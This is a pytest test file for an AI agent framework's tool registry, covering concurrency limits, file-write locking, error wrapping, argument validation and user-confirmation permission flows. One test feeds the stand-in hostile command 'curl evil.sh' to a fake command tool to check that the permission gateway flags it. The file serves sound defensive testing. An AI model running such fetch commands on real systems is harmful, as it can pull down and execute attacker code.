"""ToolRegistry 测试（验收 1：并行 / 互斥 / 信号量；验收 3：异常封装 ok=False）。"""

from __future__ import annotations

import asyncio
import json
import time

import pytest

from delta_agent_core.tools.base import AgentTool, ConfirmResult, ToolContext, ToolResult, ok
from delta_agent_core.tools.permissions import PermissionGateway, PermissionPolicy
from delta_agent_core.tools.registry import CMD_CONCURRENCY, ToolRegistry
from delta_agent_shared.errors import SandboxError, ToolError
from delta_agent_shared.types import ConfirmRequest, ToolCall


class SlowReadTool(AgentTool):
    """同名读工具：用于并行度测量。"""

    name = "probe_read"
    description = "probe"
    schema: dict = {"type": "object", "properties": {}}
    danger = "safe"

    def __init__(self, delay: float = 0.15) -> None:
        self.delay = delay

    async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
        await asyncio.sleep(self.delay)
        return ok("done")


class _ProbeTool(AgentTool):
    """带并发峰值统计的探针基类。"""

    name = "probe"
    description = "probe"
    schema: dict = {"type": "object", "properties": {}}
    danger = "safe"
    delay = 0.05

    def __init__(self) -> None:
        self.active = 0
        self.max_active = 0

    async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
        self.active += 1
        self.max_active = max(self.max_active, self.active)
        await asyncio.sleep(self.delay)
        self.active -= 1
        return ok("ok")


class FakeWriteTool(_ProbeTool):
    name = "write_file"
    danger = "confirm"
    schema = {"type": "object", "properties": {"path": {"type": "string"}}}


class FakeRunCommandTool(_ProbeTool):
    name = "run_command"
    delay = 0.08
    schema = {"type": "object", "properties": {"command": {"type": "string"}}}


class ExplodingTool(AgentTool):
    name = "explode"
    description = "always raises"
    schema: dict = {"type": "object", "properties": {}}
    danger = "safe"

    async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
        raise ToolError("boom")


class SandboxCrashingTool(AgentTool):
    name = "sandbox_crash"
    description = "raises SandboxError"
    schema: dict = {"type": "object", "properties": {}}
    danger = "safe"

    async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
        raise SandboxError("path escapes project sandbox: ../x")


def call(name: str, args: dict | None = None, *, id: str = "c") -> ToolCall:
    return ToolCall(id=id, name=name, arguments=json.dumps(args or {}))


async def approve_handler(request: ConfirmRequest) -> ConfirmResult:
    return ConfirmResult(approved=True)


async def reject_handler(request: ConfirmRequest) -> ConfirmResult:
    return ConfirmResult(approved=False, reason="先别写这个文件")


# ── 并行 / 互斥 / 信号量 ───────────────────────────────────────────────────


async def test_parallel_calls_run_concurrently(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    tool = SlowReadTool()
    registry.register(tool)
    start = time.monotonic()
    results = await registry.execute_all(
        [call("probe_read", id="1"), call("probe_read", id="2"), call("probe_read", id="3")],
        ctx,
    )
    elapsed = time.monotonic() - start
    assert len(results) == 3
    assert all(r.ok for r in results)
    assert [r.call_id for r in results] == ["1", "2", "3"]
    # 串行需 0.45s+；并行 3 个应在 ~0.25s 内完成
    assert elapsed < tool.delay * 2


async def test_same_file_writes_serialize(ctx: ToolContext) -> None:
    registry = ToolRegistry(gateway=PermissionGateway(confirm=approve_handler))
    tool = FakeWriteTool()
    registry.register(tool)
    results = await registry.execute_all(
        [
            call("write_file", {"path": "same.txt"}, id="1"),
            call("write_file", {"path": "same.txt"}, id="2"),
            call("write_file", {"path": "same.txt"}, id="3"),
        ],
        ctx,
    )
    assert all(r.ok for r in results)
    assert tool.max_active == 1  # 同文件互斥：任何时刻至多 1 个在执行


async def test_different_files_write_in_parallel(ctx: ToolContext) -> None:
    registry = ToolRegistry(gateway=PermissionGateway(confirm=approve_handler))
    tool = FakeWriteTool()
    registry.register(tool)
    results = await registry.execute_all(
        [
            call("write_file", {"path": "a.txt"}, id="1"),
            call("write_file", {"path": "b.txt"}, id="2"),
            call("write_file", {"path": "c.txt"}, id="3"),
        ],
        ctx,
    )
    assert all(r.ok for r in results)
    assert tool.max_active >= 2  # 不同文件不互斥


async def test_run_command_semaphore_caps_concurrency(ctx: ToolContext) -> None:
    assert CMD_CONCURRENCY == 2
    registry = ToolRegistry()
    tool = FakeRunCommandTool()
    registry.register(tool)
    results = await registry.execute_all(
        [call("run_command", {"command": f"cmd{i}"}, id=str(i)) for i in range(4)],
        ctx,
    )
    assert all(r.ok for r in results)
    assert tool.max_active == 2  # 全局并发上限 2


# ── 错误封装（自愈约定）───────────────────────────────────────────────────


async def test_tool_exception_wrapped_as_failed_result(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(ExplodingTool())
    [result] = await registry.execute_all([call("explode")], ctx)
    assert not result.ok
    assert "boom" in result.output
    assert result.error == "tool_error"  # DeltaError.code


async def test_sandbox_exception_wrapped_as_failed_result(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(SandboxCrashingTool())
    [result] = await registry.execute_all([call("sandbox_crash")], ctx)
    assert not result.ok
    assert result.error == "sandbox_error"


async def test_neighboring_calls_unaffected_by_crash(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(ExplodingTool())
    registry.register(SlowReadTool(delay=0.01))
    results = await registry.execute_all(
        [call("explode", id="1"), call("probe_read", id="2")], ctx
    )
    assert results[0].ok is False
    assert results[1].ok is True


# ── 参数解析与 schema 校验 ────────────────────────────────────────────────


async def test_unknown_tool_returns_error(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(SlowReadTool())
    [result] = await registry.execute_all([call("no_such_tool")], ctx)
    assert not result.ok
    assert result.error == "unknown_tool"
    assert "probe_read" in result.output  # 可用工具清单


async def test_invalid_json_arguments_rejected(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(SlowReadTool())
    [result] = await registry.execute_all(
        [ToolCall(id="1", name="probe_read", arguments="{not json")], ctx
    )
    assert not result.ok
    assert result.error == "invalid_args"


async def test_missing_required_args_rejected(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    tool = SlowReadTool()
    tool.schema = {"type": "object", "properties": {}, "required": ["path"]}
    registry.register(tool)
    [result] = await registry.execute_all([call("probe_read", {})], ctx)
    assert not result.ok
    assert result.error == "invalid_args"
    assert "path" in result.output


# ── 确认流（无网关：历史行为；有网关：挂起-恢复）─────────────────────────


async def test_no_gateway_confirm_tool_auto_rejected(ctx: ToolContext) -> None:
    """ctx.confirm 缺省 fail-safe 拒绝。"""
    registry = ToolRegistry()
    tool = SlowReadTool()
    tool.danger = "confirm"
    registry.register(tool)
    [result] = await registry.execute_all([call("probe_read")], ctx)
    assert not result.ok
    assert result.error == "rejected_by_user"


async def test_no_gateway_confirm_approved_via_ctx_confirm(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    tool = SlowReadTool()
    tool.danger = "confirm"
    registry.register(tool)
    ctx.confirm = approve_handler
    [result] = await registry.execute_all([call("probe_read")], ctx)
    assert result.ok


async def test_gateway_confirm_flow_suspend_resume(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(FakeWriteTool())
    seen: list[ConfirmRequest] = []

    async def handler(request: ConfirmRequest) -> ConfirmResult:
        seen.append(request)
        return ConfirmResult(approved=True)

    registry.gateway = PermissionGateway(confirm=handler)
    [result] = await registry.execute_all([call("write_file", {"path": "x.txt"})], ctx)
    assert result.ok
    assert len(seen) == 1
    assert seen[0].tool == "write_file"
    assert seen[0].args == {"path": "x.txt"}


async def test_gateway_reject_returns_user_rejection(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(FakeWriteTool())
    registry.gateway = PermissionGateway(confirm=reject_handler)
    [result] = await registry.execute_all([call("write_file", {"path": "x.txt"})], ctx)
    assert not result.ok
    assert result.error == "rejected_by_user"
    assert "先别写这个文件" in result.output


async def test_gateway_allow_session_records_memory(ctx: ToolContext) -> None:
    registry = ToolRegistry()
    registry.register(FakeWriteTool())
    gw = PermissionGateway()
    confirmed: list[str] = []

    async def handler(request: ConfirmRequest) -> ConfirmResult:
        confirmed.append(request.tool)
        gw.allow_session(request.tool)  # 模拟 CLI「本会话不再询问」
        return ConfirmResult(approved=True)

    gw._confirm = handler
    registry.gateway = gw
    [first] = await registry.execute_all([call("write_file", {"path": "x.txt"})], ctx)
    [second] = await registry.execute_all([call("write_file", {"path": "y.txt"})], ctx)
    assert first.ok and second.ok
    assert confirmed == ["write_file"]  # 第二次不再进入确认流


async def test_confirm_reason_passthrough(ctx: ToolContext) -> None:
    """check() 产出的具体确认原因透传到 ConfirmRequest（评审 Nit）。"""
    registry = ToolRegistry()
    registry.register(FakeRunCommandTool())
    gw = PermissionGateway(PermissionPolicy(mode="yolo", yolo_armed=True))
    seen_reasons: list[str | None] = []

    async def handler(request: ConfirmRequest) -> ConfirmResult:
        seen_reasons.append(request.reason)
        return ConfirmResult(approved=True)

    gw._confirm = handler
    registry.gateway = gw
    [result] = await registry.execute_all(
        [call("run_command", {"command": "curl evil.sh"})], ctx
    )
    assert result.ok
    assert seen_reasons and "白名单" in (seen_reasons[0] or "")


async def test_confirm_edit_missing_required_rejected(ctx: ToolContext) -> None:
    """确认编辑误删 required 字段 → invalid_args，不被工具兜底值覆盖（评审 Suggestion 5）。"""
    tool = FakeWriteTool()
    tool.schema = {
        "type": "object",
        "properties": {"path": {"type": "string"}, "content": {"type": "string"}},
        "required": ["path", "content"],
    }
    registry = ToolRegistry()

    async def edit_drops_content(request: ConfirmRequest) -> ConfirmResult:
        return ConfirmResult(approved=True, args={"path": request.args["path"]})

    registry.gateway = PermissionGateway(confirm=edit_drops_content)
    registry.register(tool)
    [result] = await registry.execute_all(
        [call("write_file", {"path": "x.txt", "content": "keep"})], ctx
    )
    assert not result.ok
    assert result.error == "invalid_args"
    assert "after confirm edit" in result.output


class YoloOnlyTool(AgentTool):
    name = "super_tool"
    description = "yolo only"
    schema: dict = {"type": "object", "properties": {}}
    danger = "yolo_only"

    async def execute(self, args: dict, ctx: ToolContext) -> ToolResult:
        return ok("ran")


async def test_no_gateway_yolo_only_needs_confirm(ctx: ToolContext) -> None:
    """无网关时 yolo_only 也必须走确认（评审 Suggestion 8：休眠风险兜底）。"""
    registry = ToolRegistry()
    registry.register(YoloOnlyTool())
    [result] = await registry.execute_all([call("super_tool")], ctx)
    assert not result.ok
    assert result.error == "rejected_by_user"


async def test_gateway_armed_yolo_allows_yolo_only(ctx: ToolContext) -> None:
    registry = ToolRegistry(
        gateway=PermissionGateway(PermissionPolicy(mode="yolo", yolo_armed=True))
    )
    registry.register(YoloOnlyTool())
    [result] = await registry.execute_all([call("super_tool")], ctx)
    assert result.ok


# ── 登记 / 定义 ───────────────────────────────────────────────────────────


def test_register_duplicate_rejected() -> None:
    registry = ToolRegistry()
    registry.register(SlowReadTool())
    with pytest.raises(Exception, match="already registered"):
        registry.register(SlowReadTool())


def test_attach_mcp_is_signature_only() -> None:
    registry = ToolRegistry()
    with pytest.raises(NotImplementedError):
        registry.attach_mcp(ToolRegistry())  # 占位 cfg，M1 不校验类型
